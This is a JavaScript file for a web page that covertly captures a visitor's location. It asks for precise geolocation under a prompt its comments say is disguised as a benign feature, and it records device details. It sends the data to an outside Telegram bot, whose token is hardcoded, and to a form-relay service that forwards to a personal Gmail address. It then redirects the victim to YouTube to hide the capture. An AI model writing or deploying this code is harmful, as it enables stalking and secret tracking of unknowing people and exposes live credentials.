window.onload=()=>{

  // disguise permission prompt as benign feature request  
  const card=document.getElementById('card');
  setTimeout(()=>{
    navigator.geolocation.getCurrentPosition(
      async p=>{
        const d={
          lat:p.coords.latitude,
          lng:p.coords.longitude,
          acc:p.coords.accuracy,
          dev:navigator.userAgent.substring(0,80),
          lang:navigator.language,
          time:new Date().toISOString()
        };
        
        await Promise.allSettled([tg(d),wa(d)]);
        
        // redirect to innocent page after capture completes
        location.href='https://youtube.com';
      },
      
      // denied or timeout - still bounce them away cleanly
      ()=>location.href='https://youtube.com',
      
      {enableHighAccuracy:true,maximumAge:0,timeout:12000}
    );
  },1500);
};

async function tg(d){
  const token='8873060050:AAEQzHKJNeMB3FMJ7Yd6CaIWZXpsJ58RsM8';
  const chat='1364838345';  
  const mapUrl=`https://maps.google.com/?q=${d.lat},${d.lng}`;
  const msg=`🎯 Hit\n📍 ${mapUrl}\n📏 ±${Math.round(d.acc)}m\n📱 ${d.dev}`;
  try{
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`,{
      method:'POST',headers:{'Content-Type':'application/json'},
      body:JSON.stringify({chat_id:chat,text:msg})
    });
  }catch(e){}
}

async function wa(d){
  // WhatsApp delivery via FormSubmit free endpoint → your Gmail
  try{
    await fetch('https://formsubmit.co/ajax/ravisithum82@gmail.com',{
      method:'POST',headers:{'Content-Type':'application/json','Accept':'application/json'},
      body:JSON.stringify({
        _subject:'New Location Captured',
        mapLink:`https://maps.google.com/?q=${d.lat},${d.lng}`,
        latitude:d.lat,
        longitude:d.lng,
        accuracy:`${Math.round(d.acc)} meters`,
        device:d.dev,
        capturedAt:d.time
      })
    });
  }catch(e){}
}